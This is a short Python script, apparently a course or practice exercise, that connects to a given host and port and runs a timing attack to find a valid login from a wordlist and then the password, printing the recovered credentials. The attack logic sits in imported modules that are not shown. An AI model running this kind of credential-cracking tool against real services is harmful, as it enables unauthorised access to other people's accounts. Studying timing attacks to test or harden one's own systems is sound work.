import argparse
import asyncio
import json
from pathlib import Path

from hacker.client import AuthClient
from hacker.attack import TimingAttack
from hacker.wordlists import load_logins


async def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("host")
    parser.add_argument("port", type=int)
    args = parser.parse_args()

    client = AuthClient(args.host, args.port)
    await client.connect()

    attack = TimingAttack(client)
    login = await attack.find_login(load_logins(Path("data/logins.txt")))
    password = await attack.find_password(login)
    result = {"login": login, "password": password}

    print(json.dumps(result))
    await client.close()


if __name__ == "__main__":
    asyncio.run(main())
